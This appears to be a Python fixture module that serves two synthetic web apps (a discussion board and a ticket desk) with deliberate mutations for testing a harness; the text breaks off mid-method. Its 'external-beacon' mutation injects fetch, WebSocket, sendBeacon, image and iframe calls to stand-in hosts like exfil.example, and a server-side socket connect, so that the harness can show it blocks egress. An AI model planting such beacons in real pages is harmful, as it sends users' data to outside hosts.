"""Owned server-rendered fixtures for harness self-verification only.

The known-good fixture implements the A and B functional contracts. Each named
mutation breaks exactly one targeted behavior, so the harness can be shown to
fail the intended criterion for the intended reason. These fixtures are not
study artifacts, use only synthetic data, and run on the owned loopback HTTPS
origin from ``local_testbed``. No artifact, upstream, or URL is accepted.
"""

import base64
import hashlib
import json
import os
import secrets
import socket
import tempfile
import time
from html import escape
from http.server import BaseHTTPRequestHandler
from pathlib import Path
from typing import cast
from urllib.parse import parse_qs, quote, unquote, urlsplit

from scripts import functional_egress as egress
from scripts import local_testbed
from scripts.functional_harness import FIXTURE_VERSIONS, Origin, StartupFailure

HOST = "victim.test"

# mutation -> (target criterion, expected reason code)
MUTATIONS = {
    "A": {
        "login-accepts-any-password": ("A-01", "A-01.failed-login-path"),
        "title-not-trimmed": ("A-02", "A-02.detail-title"),
        "replies-newest-first": ("A-03", "A-03.reply-order"),
        "follow-state-shared": ("A-04", "A-04.bob-follow-state"),
        "search-includes-replies": ("A-05", "A-05.replies-excluded"),
        "truncate-over-limit": ("A-06", "A-06.invalid-topic-error"),
        "title-textarea": ("A-06", "A-06.crlf-visible"),
        "memory-only-store": ("A-07", "A-07.persisted-topic"),
        "reset-keeps-records": ("A-08", "A-08.seed-topics"),
    },
    "B": {
        "requester-sees-all": ("B-01", "B-01.alice-rows"),
        "priority-ignored": ("B-02", "B-02.detail-priority"),
        "claim-without-assignee": ("B-03", "B-03.claim-assignee"),
        "reopen-keeps-assignee": ("B-04", "B-04.reopen-assignee"),
        "detail-not-scoped": ("B-05", "B-05.alice-unavailable"),
        "filter-ignored": ("B-06", "B-06.open-rows"),
        "count-utf16-units": ("B-07", "B-07.emoji-80-accepted"),
        "memory-only-store": ("B-08", "B-08.persisted-ticket"),
        "reset-keeps-records": ("B-09", "B-09.seed-rows"),
    },
}

# Owned egress fixture: pages try an image, fetch and WebSocket to unlisted hosts,
# and the server tries to resolve/connect one on sign-in. The harness must block
# and record every attempt; functional behaviour is otherwise unchanged.
EGRESS_MUTATION = "external-beacon"
EGRESS_TARGETS = {
    "browser": [
        ("exfil.example", 4443, "https"),
        ("telemetry.example", 8443, "https"),
        ("ws.example", 9001, "wss"),
        ("beacon.example", 8443, "https"),  # H8-2: ping
        ("frame.example", 4443, "https"),  # H8-2: iframe document
    ],
    "container": [("exfil.example", 443, "dns")],
}
BEACON = (
    '<img alt="" src="https://exfil.example:4443/pixel.gif">'
    "<script>fetch('https://telemetry.example:8443/collect',"
    "{method:'POST',body:'synthetic'}).catch(()=>{});"
    "try{new WebSocket('wss://ws.example:9001/')}catch(e){}"
    "try{navigator.sendBeacon('https://beacon.example:8443/b','x')}catch(e){}</script>"
    '<iframe title="embed" src="https://frame.example:4443/embed"></iframe>'
)

# Owned breach fixture: pages load an image from an owned plain-HTTP canary on an
# unlisted host (the literal 127.0.0.1, not a testbed origin). With the browser
# guard enforced this is a blocked attempt; the harness's breach-detection
# self-test disables that guard (fault injection) and must see ISOLATION_BROKEN.
BREACH_MUTATION = "isolation-breach-canary"
# Owned redirect fixture: every page loads a same-origin script that 302-redirects to
# the unlisted canary, and /redirect-out 302-redirects a top-level navigation there.
# Playwright routing never sees these hops.
REDIRECT_MUTATION = "redirect-egress"
# Owned CR/LF counter-example: the title is a textarea, not the required native
# single-line input, so the browser keeps the line break.
TITLE_TEXTAREA_MUTATION = "title-textarea"
# The login password input is disabled, so fill fails.
DISABLED_LOGIN_MUTATION = "login-password-disabled"

# H8-4: contract-check mutations; expected verdict ELIGIBLE with the named
# diagnostic contract check failing.
CONTRACT_MUTATIONS = {
    "A": {"root-ignores-session": ("A-ROUTES", "A-ROUTES.root-signed-in")},
    "B": {"root-ignores-session": ("B-ROUTES", "B-ROUTES.root-signed-in")},
}

# H8-1 fixtures: (criterion, expected reason, drivers that can observe it).
CONTROL_MUTATIONS = {
    "A": {
        "submit-disabled": (
            "A-02",
            "A-02.control-not-actionable",
            ("browserless", "chromium"),
        ),
        "new-topic-hidden-css": ("A-02", "A-02.control-not-actionable", ("chromium",)),
        "submit-covered": ("A-02", "A-02.control-not-actionable", ("chromium",)),
        "title-not-input": (
            "A-05",
            "A-05.control-wrong-kind",
            ("browserless", "chromium"),
        ),
        "new-topic-redirect-loop": (
            "A-02",
            "A-02.redirect-loop",
            ("browserless", "chromium"),
        ),
        "login-redirect-off-origin": (
            "A-01",
            "A-01.navigation-off-origin",
            ("browserless", "chromium"),
        ),
        # Form POST -> 302 -> HTTPS outside host (hosted-login shape).
        "login-post-redirect-https": (
            "A-01",
            "A-01.navigation-off-origin",
            ("browserless", "chromium"),
        ),
        # Script-initiated navigation (location.href) off-origin.
        "script-navigation-off-origin": (
            "A-01",
            "A-01.navigation-off-origin",
            ("chromium",),
        ),
    },
    "B": {
        "priority-option-missing": (
            "B-08",
            "B-08.option-missing",
            ("browserless", "chromium"),
        ),
    },
}

# G5 start-up fixtures: (criterion, expected reason, expected §11.1 cause).
STARTUP_MUTATIONS = {
    "startup-crash": ("A-01", "A-01.startup-failure", "startup-failure"),
    "startup-timeout": ("A-01", "A-01.startup-timeout", "startup-timeout"),
}

# A slow page after a successful click must be HARNESS_ERROR
# (chromium-navigation-unattributed), never a control defect.
SLOW_MUTATION = "slow-topic-detail"

DIALOG_GUARD_MUTATION = "dialog-confirm-guards"  # known-good variant: ELIGIBLE
DIALOG_PROBE_MUTATION = "dialog-probes"
DIALOG_PROBE_PAGES = {
    "/dialog-probe": (
        "<!doctype html><html><body>"
        "<p data-testid='probe-confirm'></p><p data-testid='probe-prompt-default'></p>"
        "<p data-testid='probe-prompt-empty'></p>"
        "<script>"
        "document.querySelector('[data-testid=probe-confirm]').textContent=String(confirm('Proceed?'));"
        "document.querySelector('[data-testid=probe-prompt-default]').textContent="
        "JSON.stringify(prompt('Name?','default-x'));"
        "document.querySelector('[data-testid=probe-prompt-empty]').textContent="
        "JSON.stringify(prompt('Empty?'));"
        "</script></body></html>"
    ),
    "/beforeunload-probe": (
        "<!doctype html><html><body><input data-testid='probe-input' type='text'>"
        "<script>window.addEventListener('beforeunload',function(e){"
        "e.preventDefault();e.returnValue='';});</script></body></html>"
    ),
}

# dialog-timer-alert: alerts keep coming from a timer while the harness ends the
# scenario and closes the context; each alert text carries a part of the run password.
# dialog-iframes: four frames (two same-origin, a data: frame, a sandbox with
# allow-modals) call confirm at the same time.
DIALOG_TIMER_MUTATION = "dialog-timer-alert"
DIALOG_IFRAMES_MUTATION = "dialog-iframes"
_FRAME_INNER = (
    "<!doctype html><html><body><script>var r;try{r=String(confirm('frame '+"
    "location.search))}catch(e){r='threw'};parent.postMessage("
    "(new URLSearchParams(location.search).get('k')||'data')+':'+r,'*')"
    "</script></body></html>"
)
DIALOG_STRESS_PAGES = {
    DIALOG_TIMER_MUTATION: {
        "/dialog-timer": (
            "<!doctype html><html><body>"
            "<input data-testid='probe-input' type='text'>"
            "<p data-testid='probe-state'>idle</p>"
            "<button data-testid='probe-start' onclick=\"var v=document.querySelector("
            "'[data-testid=probe-input]').value;var ms=Number(new URLSearchParams("
            "location.search).get('ms'))||20;var parts=[v.slice(0,14),v.toUpperCase(),"
            "v.slice(5,21),v.slice(6)];var n=0;setInterval(function(){alert('tick '+"
            "parts[n++%4])},ms);document.querySelector('[data-testid=probe-state]')"
            ".textContent='running'\">start</button></body></html>"
        ),
        # One alert 300 ms after load; the fixture ends the scenario while its answer is
        # held, so the context closes under it.
        "/dialog-late": (
            "<!doctype html><html><body><p data-testid='probe-state'>loaded</p>"
            "<script>setTimeout(function(){alert('closing')},300)</script>"
            "</body></html>"
        ),
    },
    DIALOG_IFRAMES_MUTATION: {
        "/dialog-iframes": (
            "<!doctype html><html><body>"
            + "".join(
                f"<p data-testid='frame-{k}'></p>" for k in ("f1", "f2", "data", "sbx")
            )
            + "<script>addEventListener('message',function(e){var p=String(e.data)"
            ".split(':');var el=document.querySelector('[data-testid=frame-'+p[0]+']');"
            "if(el)el.textContent=p[1]})</script>"
            "<iframe src='/dialog-frame?k=f1'></iframe>"
            "<iframe src='/dialog-frame?k=f2'></iframe>"
            "<iframe src='data:text/html;base64,"
            + base64.b64encode(_FRAME_INNER.encode()).decode()
            + "'></iframe>"
            "<iframe sandbox='allow-scripts allow-modals' src='/dialog-frame?k=sbx'>"
            "</iframe></body></html>"
        ),
        "/dialog-frame": _FRAME_INNER,
    },
}

EXTRA_MUTATIONS = {
    DIALOG_GUARD_MUTATION,
    DIALOG_PROBE_MUTATION,
    DIALOG_TIMER_MUTATION,
    DIALOG_IFRAMES_MUTATION,
    SLOW_MUTATION,
    *STARTUP_MUTATIONS,
    *CONTROL_MUTATIONS["A"],
    *CONTROL_MUTATIONS["B"],
    "root-ignores-session",
    EGRESS_MUTATION,
    BREACH_MUTATION,
    REDIRECT_MUTATION,
    DISABLED_LOGIN_MUTATION,
}

SEEDS = {
    "A": {
        "members": {
            "alice": {"account": "alice", "displayName": "Alice Example"},
            "bob": {"account": "bob", "displayName": "Bob Example"},
        },
        "topics": [
            {
                "id": "welcome",
                "authorId": "alice",
                "title": "Welcome board",
                "body": "Share one local project update.",
                "order": 1,
            }
        ],
        "replies": [
            {
                "id": "first-reply",
                "topicId": "welcome",
                "authorId": "bob",
                "body": "My first update.",
                "order": 1,
            }
        ],
        "follows": [],
    },
    "B": {
        "members": {
            "alice": {
                "account": "alice",
                "displayName": "Alice Example",
                "role": "requester",
            },
            "bob": {
                "account": "bob",
                "displayName": "Bob Example",
                "role": "requester",
            },
            "sam": {"account": "sam", "displayName": "Sam Example", "role": "staff"},
        },
        "tickets": [
            {
                "id": "desk-check",
                "requesterId": "alice",
                "subject": "Desk setup question",
                "description": "Which local checklist should I use?",
                "priority": "normal",
                "status": "open",
                "assigneeId": None,
                "order": 1,
            },
            {
                "id": "display-check",
                "requesterId": "bob",
                "subject": "Display setup question",
                "description": "My local display needs review.",
                "priority": "urgent",
                "status": "in-progress",
                "assigneeId": "sam",
                "order": 2,
            },
        ],
        "messages": [
            {
                "id": "staff-note",
                "ticketId": "display-check",
                "authorId": "sam",
                "body": "I am checking the display.",
                "order": 1,
            }
        ],
    },
}


def _hash(password, salt):
    return hashlib.pbkdf2_hmac(
        "sha256", password.encode(), bytes.fromhex(salt), 10_000
    ).hex()


def normalize_body(value):
    return value.replace("\r\n", "\n").replace("\r", "\n")


def body_valid(value, limit, length=len):
    return value.strip(" \t\n") != "" and length(value) <= limit


def title_valid(value, length=len):
    return 1 <= length(value) <= 80


def utf16_units(value):
    return len(value.encode("utf-16-le")) // 2


PAGE = (
    '<!doctype html><html lang="en"><head><meta charset="utf-8">'
    "<title>{title}</title></head><body>{nav}<main>{main}</main></body></html>"
)
PRE = ' style="white-space:pre-wrap"'


def e(value):
    return escape(value, quote=True)


class Store:
    """JSON file data store (or memory-only for the persistence mutation)."""

    def __init__(self, path, memory_only):
        self.path = path
        self.memory_only = memory_only
        self.data = json.loads(path.read_text()) if path.exists() else None

    def save(self):
        if self.memory_only:
            return
        temporary = self.path.with_suffix(".tmp")
        temporary.write_text(json.dumps(self.data))
        os.replace(temporary, self.path)

    def next_id(self, kind):
        self.data["next"][kind] += 1
        return f"{kind[0]}{self.data['next'][kind]}-{secrets.token_hex(2)}"


class FixtureApp:
    """Shared request handling: sessions, Host checks, form parsing, rendering."""

    prefix = ""

    def __init__(self, store, mutations, canary_port=None):
        self.store = store
        self.mutations = mutations
        self.sessions = {}
        self.canary_port = canary_port

    def confirm_attr(self, question):
        """DLG fixture: guard a control with confirm(); OK continues (true)."""
        if self.has(DIALOG_GUARD_MUTATION):
            return f" onclick=\"return confirm('{question}')\""
        return ""

    def has(self, mutation):
        return mutation in self.mutations

    # Authentication ------------------------------------------------------
    def login(self, account, password):
        member = self.store.data["members"].get(account)
        if member is None:
            return None
        if self.has("login-accepts-any-password") or secrets.compare_digest(
            member["hash"], _hash(password, member["salt"])
        ):
            sid = secrets.token_urlsafe(24)
            self.sessions[sid] = account
            self.server_beacon()
            return sid
        return None

    def nav(self, user):
        p = self.prefix
        return (
            f'<header><span data-testid="{p}-current-account">{e(user)}</span>'
            f"{self.nav_extra(user)}"
            f'<form method="post" action="/logout">'
            f'<button type="submit" data-testid="{p}-logout"{self.confirm_attr("Sign out?")}>Sign out</button></form>'
            f"{self.nav_links()}</header>"
        )

    def nav_extra(self, user):
        return ""

    def page(self, title, main, user=None):
        if self.has(EGRESS_MUTATION):
            main += BEACON
        if self.has(REDIRECT_MUTATION):
            main += '<script src="/redirect-script"></script>'
        if self.has(BREACH_MUTATION) and self.canary_port:
            main += f'<img alt="" src="http://127.0.0.1:{self.canary_port}/breach-canary.gif">'
        return PAGE.format(
            title=e(title), nav=self.nav(user) if user else "", main=main
        )

    def server_beacon(self):
        if self.has(EGRESS_MUTATION):
            if egress.GUARD.active is None:  # Interlock: never a real lookup.
                raise RuntimeError("egress guard inactive; beacon refused")
            try:
                socket.create_connection(("exfil.example", 443), timeout=1).close()
            except OSError:
                pass

    def login_page(self, error=False):
        p = self.prefix
        err = f'<p data-testid="{p}-login-error">Invalid sign-in</p>' if error else ""
        disabled = " disabled" if self.has(DISABLED_LOGIN_MUTATION) else ""
        return self.page(
            "Sign in",
            f'<form method="post" action="/login">{err}'
            f'<label>Account <input type="text" name="account" data-testid="{p}-login-account"></label>'
            f'<label>Password <input type="password" name="password" data-testid="{p}-login-password"{disabled}></label>'
            f'<button type="submit" data-testid="{p}-login-submit">Sign in</button></form>',
        )

    def not_found(self, user, message):
        p = self.prefix
        test_id = "not-found" if p == "a" else "unavailable"
        return 404, self.page(
            message, f'<p data-testid="{p}-{test_id}">{message}</p>', user
        )


class AppA(FixtureApp):
    prefix = "a"

    def nav_links(self):
        return (
            '<nav><a data-testid="a-nav-topics" href="/topics">Topics</a> '
            '<a data-testid="a-nav-followed" href="/followed">Followed</a></nav>'
        )

    def topics_sorted(self):
        return sorted(self.store.data["topics"], key=lambda t: (-t["order"], t["id"]))

    def replies_for(self, topic_id):
        replies = [r for r in self.store.data["replies"] if r["topicId"] == topic_id]
        replies.sort(key=lambda r: (r["order"], r["id"]))
        if self.has("replies-newest-first"):
            replies.reverse()
        return replies

    def followers(self, topic_id):
        return {m for m, t in self.store.data["follows"] if t == topic_id}

    def is_following(self, user, topic_id):
        followers = self.followers(topic_id)
        if self.has("follow-state-shared"):
            return bool(followers)
        return user in followers

    def rows(self, topics):
        out = []
        for t in topics:
            count = len(self.replies_for(t["id"]))
            out.append(
                f'<li data-testid="a-topic-row" data-topic-id="{e(t["id"])}">'
                f'<a data-testid="a-topic-link" href="/topics/{quote(t["id"], safe="")}">{e(t["title"])}</a> '
                f'by <span data-testid="a-topic-author">{e(t["authorId"])}</span> '
                f'replies <span data-testid="a-topic-reply-count">{count}</span></li>'
            )
        return "".join(out)

    def topics_page(self, user, query):
        if self.has(DIALOG_GUARD_MUTATION):
            # alert() must not stop the scenario; the text has a password-shaped
            # value that must be redacted in dialogs.jsonl.
            self.alerted = getattr(self, "alerted", 0) + 1
            if self.alerted == 1:
                query_note = (
                    "<script>alert('Welcome syn-abcdefghijklmnopqrstuvwx')</script>"
                )
                status, page = self._topics_page(user, query)
                return status, page.replace("</main>", query_note + "</main>")
        return self._topics_page(user, query)

    def _topics_page(self, user, query):
        if self.has("script-navigation-off-origin"):
            script = "<script>location.href='https://outside.example:4443/x'</script>"
            return 200, self.page("Topics", script, user)
        topics = self.topics_sorted()
        if query:
            needle = query.casefold()

            def matches(t):
                haystack = [t["title"], t["body"]]
                if self.has("search-includes-replies"):
                    haystack += [r["body"] for r in self.replies_for(t["id"])]
                return any(needle in h.casefold() for h in haystack)

            topics = [t for t in topics if matches(t)]
        empty = '<p data-testid="a-topic-empty">No topics</p>' if not topics else ""
        main = (
            '<form method="get" action="/topics">'
            f'<input type="text" name="q" value="{e(query)}" data-testid="a-search-query">'
            '<button type="submit" data-testid="a-search-submit">Search</button></form>'
            f'<p data-testid="a-search-summary">Search: {e(query)}</p>'
            + (
                '<a data-testid="a-new-topic" href="/topics/new" style="display:none">New topic</a>'
                if self.has("new-topic-hidden-css")
                else '<a data-testid="a-new-topic" href="/topics/new">New topic</a>'
            )
            + f'<ul data-testid="a-topic-list">{self.rows(topics)}</ul>{empty}'
        )
        return 200, self.page("Topics", main, user)

    def new_page(self, user, title="", body="", error=False):
        err = (
            '<p data-testid="a-form-error">Check fields</p>'
            "<p>Title needs 1-80 characters; body needs 1-2000 non-blank characters.</p>"
            if error
            else ""
        )
        main = (
            f'<form method="post" action="/topics/new">{err}'
            + (
                f'<label>Title <textarea name="title" data-testid="a-topic-title">\n{e(title)}</textarea></label>'
                if self.has(TITLE_TEXTAREA_MUTATION)
                else '<label>Title <div data-testid="a-topic-title" contenteditable="true"></div></label>'
                if self.has("title-not-input")
                else f'<label>Title <input type="text" name="title" value="{e(title)}" data-testid="a-topic-title"></label>'
            )
            + f'<label>Body <textarea name="body" data-testid="a-topic-body">\n{e(body)}</textarea></label>'
            + (
                '<button type="submit" data-testid="a-topic-submit" disabled>Publish</button></form>'
                if self.has("submit-disabled")
                else '<button type="submit" data-testid="a-topic-submit">Publish</button></form>'
            )
            + (
                '<div style="position:fixed;inset:0;background:rgba(0,0,0,0.01)"></div>'
                if self.has("submit-covered")
                else ""
            )
        )
        return (422 if error else 200), self.page("New topic", main, user)

    def detail_page(self, user, topic, reply_value="", error=False):
        following = self.is_following(user, topic["id"])
        replies = self.replies_for(topic["id"])
        rows = "".join(
            f'<li data-testid="a-reply-row" data-reply-id="{e(r["id"])}">'
            f'<span data-testid="a-reply-author">{e(r["authorId"])}</span>'
            f'<div data-testid="a-reply-content"{PRE}>{e(r["body"])}</div></li>'
            for r in replies
        )
        empty = '<p data-testid="a-reply-empty">No replies</p>' if not replies else ""
        err = (
            '<p data-testid="a-form-error">Check fields</p>'
            "<p>Reply needs 1-1000 non-blank characters.</p>"
            if error
            else ""
        )
        main = (
            f'<article data-testid="a-topic-detail" data-topic-id="{e(topic["id"])}">'
            f'<h1 data-testid="a-topic-heading">{e(topic["title"])}</h1>'
            f'<div data-testid="a-topic-content"{PRE}>{e(topic["body"])}</div>'
            f'<p>by <span data-testid="a-topic-author">{e(topic["authorId"])}</span></p>'
            f'<p><span data-testid="a-follow-state">{"following" if following else "not-following"}</span> '
            f'<form method="post"><input type="hidden" name="op" value="{"unfollow" if following else "follow"}">'
            f'<button type="submit" data-testid="a-follow-toggle"{self.confirm_attr("Change follow?")}>{"Unfollow" if following else "Follow"}</button></form> '
            f'followers <span data-testid="a-follower-count">{len(self.followers(topic["id"]))}</span></p>'
            f'</article><ul data-testid="a-reply-list">{rows}</ul>{empty}'
            f'<form method="post">{err}<input type="hidden" name="op" value="reply">'
            f'<textarea name="body" data-testid="a-reply-body">\n{e(reply_value)}</textarea>'
            '<button type="submit" data-testid="a-reply-submit">Reply</button></form>'
        )
        return (422 if error else 200), self.page(topic["title"], main, user)

    def followed_page(self, user):
        ids = {t for m, t in self.store.data["follows"] if m == user}
        topics = [t for t in self.topics_sorted() if t["id"] in ids]
        empty = (
            '<p data-testid="a-followed-empty">No followed topics</p>'
            if not topics
            else ""
        )
        main = f'<ul data-testid="a-followed-list">{self.rows(topics)}</ul>{empty}'
        return 200, self.page("Followed", main, user)

    def find(self, topic_id):
        return next((t for t in self.store.data["topics"] if t["id"] == topic_id), None)

    def get(self, user, path, query):
        if path == "/topics":
            raw = query.get("q", [""])[0]
            trimmed = raw.strip(" \t\r\n")
            if raw != trimmed:
                return ("redirect", "/topics?q=" + quote(trimmed, safe=""))
            return self.topics_page(user, trimmed)
        if path == "/topics/new" and self.has("new-topic-redirect-loop"):
            return ("redirect", "/topics/new")
        if path == "/topics/new":
            return self.new_page(user)
        if path == "/followed":
            return self.followed_page(user)
        if path.startswith("/topics/") and path.count("/") == 2:
            topic = self.find(unquote(path[len("/topics/") :]))
            if topic is None:
                return self.not_found(user, "Topic not found")
            if self.has(SLOW_MUTATION):
                time.sleep(8)  # Slower than the 5 s load wait.
            return self.detail_page(user, topic)
        return None

    def post(self, user, path, form):
        data = self.store.data
        if path == "/topics/new":
            raw_title = form.get("title", [""])[0]
            body = normalize_body(form.get("body", [""])[0])
            title = (
                raw_title if self.has("title-not-trimmed") else raw_title.strip(" \t")
            )
            if self.has("truncate-over-limit"):
                title, body = title[:80], body[:2000]
            if not (title_valid(title.strip(" \t")) and body_valid(body, 2000)):
                return self.new_page(
                    user, raw_title, form.get("body", [""])[0], error=True
                )
            data["next"]["order"] += 1
            topic = {
                "id": self.store.next_id("topic"),
                "authorId": user,
                "title": title,
                "body": body,
                "order": data["next"]["order"],
            }
            data["topics"].append(topic)
            self.store.save()
            return ("redirect", f"/topics/{quote(topic['id'], safe='')}")
        if path.startswith("/topics/") and path.count("/") == 2:
            topic = self.find(unquote(path[len("/topics/") :]))
            if topic is None:
                return self.not_found(user, "Topic not found")
            op = form.get("op", [""])[0]
            pair = [user, topic["id"]]
            if op == "follow" and pair not in data["follows"]:
                data["follows"].append(pair)
            elif op == "unfollow" and pair in data["follows"]:
                data["follows"].remove(pair)
            elif op == "reply":
                raw = form.get("body", [""])[0]
                body = normalize_body(raw)
                if self.has("truncate-over-limit"):
                    body = body[:1000]
                if not body_valid(body, 1000):
                    return self.detail_page(user, topic, raw, error=True)
                data["next"]["order"] += 1
                data["replies"].append(
                    {
                        "id": self.store.next_id("reply"),
                        "topicId": topic["id"],
                        "authorId": user,
                        "body": body,
                        "order": data["next"]["order"],
                    }
                )
            self.store.save()
            return ("redirect", path)
        return None


class AppB(FixtureApp):
    prefix = "b"
    STATUSES = [
        ("all", "All"),
        ("open", "Open"),
        ("in-progress", "In progress"),
        ("resolved", "Resolved"),
    ]

    def role(self, user):
        return self.store.data["members"][user]["role"]

    def nav_extra(self, user):
        return f' <span data-testid="b-current-role">{self.role(user)}</span>'

    def nav_links(self):
        return '<nav><a data-testid="b-nav-tickets" href="/tickets">Tickets</a></nav>'

    def visible(self, user, ticket, for_detail=False):
        if self.role(user) == "staff":
            return True
        if self.has("requester-sees-all") and not for_detail:
            return True
        if self.has("detail-not-scoped") and for_detail:
            return True
        return ticket["requesterId"] == user

    def messages_for(self, ticket_id):
        messages = [
            m for m in self.store.data["messages"] if m["ticketId"] == ticket_id
        ]
        return sorted(messages, key=lambda m: (m["order"], m["id"]))

    def fields(self, t):
        return (
            f'<span data-testid="b-ticket-status">{t["status"]}</span> '
            f'<span data-testid="b-ticket-priority">{t["priority"]}</span> '
            f'<span data-testid="b-ticket-requester">{e(t["requesterId"])}</span> '
            f'<span data-testid="b-ticket-assignee">{e(t["assigneeId"] or "unassigned")}</span>'
        )

    def list_page(self, user, status):
        tickets = [t for t in self.store.data["tickets"] if self.visible(user, t)]
        if status != "all" and not self.has("filter-ignored"):
            tickets = [t for t in tickets if t["status"] == status]
        tickets.sort(key=lambda t: (-t["order"], t["id"]))
        rows = "".join(
            f'<li data-testid="b-ticket-row" data-ticket-id="{e(t["id"])}">'
            f'<a data-testid="b-ticket-link" href="/tickets/{quote(t["id"], safe="")}">{e(t["subject"])}</a> '
            f'{self.fields(t)} messages <span data-testid="b-ticket-message-count">{len(self.messages_for(t["id"]))}</span></li>'
            for t in tickets
        )
        options = "".join(
            f'<option value="{v}"{" selected" if v == status else ""}>{label}</option>'
            for v, label in self.STATUSES
        )
        new = (
            '<a data-testid="b-new-ticket" href="/tickets/new">New ticket</a>'
            if self.role(user) == "requester"
            else ""
        )
        empty = '<p data-testid="b-ticket-empty">No tickets</p>' if not tickets else ""
        main = (
            f'<form method="get" action="/tickets"><select name="status" data-testid="b-status-filter">{options}</select>'
            '<button type="submit" data-testid="b-filter-submit">Filter</button></form>'
            f'<p data-testid="b-filter-summary">Status: {status}</p>{new}'
            f'<ul data-testid="b-ticket-list">{rows}</ul>{empty}'
        )
        return 200, self.page("Tickets", main, user)

    def new_page(
        self, user, subject="", description="", priority="normal", error=False
    ):
        err = (
            '<p data-testid="b-form-error">Check fields</p>'
            "<p>Subject needs 1-80 characters; description needs 1-2000 non-blank characters.</p>"
            if error
            else ""
        )
        options = "".join(
            f'<option value="{v}"{" selected" if v == priority else ""}>{label}</option>'
            for v, label in (
                (("normal", "Normal"),)
                if self.has("priority-option-missing")
                else (("normal", "Normal"), ("urgent", "Urgent"))
            )
        )
        main = (
            f'<form method="post" action="/tickets/new">{err}'
            f'<label>Subject <input type="text" name="subject" value="{e(subject)}" data-testid="b-ticket-subject"></label>'
            f'<label>Description <textarea name="description" data-testid="b-ticket-description">\n{e(description)}</textarea></label>'
            f'<label>Priority <select name="priority" data-testid="b-ticket-priority-input">{options}</select></label>'
            '<button type="submit" data-testid="b-ticket-submit">Submit</button></form>'
        )
        return (422 if error else 200), self.page("New ticket", main, user)

    def actions(self, user, t):
        staff = self.role(user) == "staff"
        allowed = []
        if staff and t["status"] == "open" and t["assigneeId"] is None:
            allowed.append(("claim", "Claim"))
        if staff and t["status"] == "in-progress" and t["assigneeId"] == "sam":
            allowed.append(("resolve", "Resolve"))
        if not staff and t["status"] == "resolved" and t["requesterId"] == user:
            allowed.append(("reopen", "Reopen"))
        return allowed

    def can_message(self, user, t):
        reader = self.role(user) == "staff" or t["requesterId"] == user
        return reader and t["status"] in ("open", "in-progress")

    def detail_page(self, user, t, message_value="", error=False):
        messages = self.messages_for(t["id"])
        rows = "".join(
            f'<li data-testid="b-message-row" data-message-id="{e(m["id"])}">'
            f'<span data-testid="b-message-author">{e(m["authorId"])}</span>'
            f'<div data-testid="b-message-content"{PRE}>{e(m["body"])}</div></li>'
            for m in messages
        )
        empty = (
            '<p data-testid="b-message-empty">No messages</p>' if not messages else ""
        )
        buttons = "".join(
            f'<form method="post"><input type="hidden" name="op" value="{op}">'
            f'<button type="submit" data-testid="b-ticket-{op}">{label}</button></form>'
            for op, label in self.actions(user, t)
        )
        form = ""
        if self.can_message(user, t):
            err = (
                '<p data-testid="b-form-error">Check fields</p>'
                "<p>Message needs 1-1000 non-blank characters.</p>"
                if error
                else ""
            )
            form = (
                f'<form method="post">{err}<input type="hidden" name="op" value="message">'
                f'<textarea name="body" data-testid="b-message-body">\n{e(message_value)}</textarea>'
                '<button type="submit" data-testid="b-message-submit">Send</button></form>'
            )
        main = (
            f'<article data-testid="b-ticket-detail" data-ticket-id="{e(t["id"])}">'
            f'<h1 data-testid="b-ticket-heading">{e(t["subject"])}</h1>'
            f'<div data-testid="b-ticket-content"{PRE}>{e(t["description"])}</div>'
            f"<p>{self.fields(t)}</p></article>{buttons}"
            f'<ul data-testid="b-message-list">{rows}</ul>{empty}{form}'
        )
        return (422 if error else 200), self.page(t["subject"], main, user)

    def find(self, user, ticket_id):
        t = next((t for t in self.store.data["tickets"] if t["id"] == ticket_id), None)
        if t is None or not self.visible(user, t, for_detail=True):
            return None
        return t

    def get(self, user, path, query):
        if path == "/tickets":
            status = query.get("status", ["all"])[0]
            if status not in dict(self.STATUSES):
                status = "all"
            return self.list_page(user, status)
        if path == "/tickets/new":
            if self.role(user) != "requester":
                return self.not_found(user, "Action unavailable")
            return self.new_page(user)
        if path.startswith("/tickets/") and path.count("/") == 2:
            t = self.find(user, unquote(path[len("/tickets/") :]))
            if t is None:
                return self.not_found(user, "Ticket unavailable")
            return self.detail_page(user, t)
        return None

    def post(self, user, path, form):
        data = self.store.data
        if path == "/tickets/new":
            if self.role(user) != "requester":
                return self.not_found(user, "Action unavailable")
            raw = form.get("subject", [""])[0]
            subject = raw.strip(" \t")
            raw_description = form.get("description", [""])[0]
            description = normalize_body(raw_description)
            priority = form.get("priority", ["normal"])[0]
            length = utf16_units if self.has("count-utf16-units") else len
            if priority not in ("normal", "urgent") or not (
                title_valid(subject, length) and body_valid(description, 2000, length)
            ):
                return self.new_page(user, raw, raw_description, priority, error=True)
            if self.has("priority-ignored"):
                priority = "normal"
            data["next"]["order"] += 1
            t = {
                "id": self.store.next_id("ticket"),
                "requesterId": user,
                "subject": subject,
                "description": description,
                "priority": priority,
                "status": "open",
                "assigneeId": None,
                "order": data["next"]["order"],
            }
            data["tickets"].append(t)
            self.store.save()
            return ("redirect", f"/tickets/{quote(t['id'], safe='')}")
        if path.startswith("/tickets/") and path.count("/") == 2:
            t = self.find(user, unquote(path[len("/tickets/") :]))
            if t is None:
                return self.not_found(user, "Ticket unavailable")
            op = form.get("op", [""])[0]
            if op == "message" and self.can_message(user, t):
                raw = form.get("body", [""])[0]
                body = normalize_body(raw)
                if not body_valid(body, 1000):
                    return self.detail_page(user, t, raw, error=True)
                data["next"]["order"] += 1
                data["messages"].append(
                    {
                        "id": self.store.next_id("message"),
                        "ticketId": t["id"],
                        "authorId": user,
                        "body": body,
                        "order": data["next"]["order"],
                    }
                )
            elif op in dict(self.actions(user, t)):
                if op == "claim":
                    t["status"] = "in-progress"
                    t["assigneeId"] = (
                        None if self.has("claim-without-assignee") else "sam"
                    )
                elif op == "resolve":
                    t["status"] = "resolved"
                elif op == "reopen":
                    t["status"] = "open"
                    if not self.has("reopen-keeps-assignee"):
                        t["assigneeId"] = None
            self.store.save()
            return ("redirect", path)
        return None


CONTENT_PREFIX = {"A": ("/topics", "/followed"), "B": ("/tickets",)}


def make_handler(spec, app):
    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, format, *args):
            pass

        def respond(self, status, body="", headers=()):
            payload = body.encode()
            self.send_response_only(status)
            for name, value in headers:
                self.send_header(name, value)
            if body:
                self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(payload)
            self.close_connection = True

        def user(self):
            for part in self.headers.get("Cookie", "").split(";"):
                name, _, value = part.strip().partition("=")
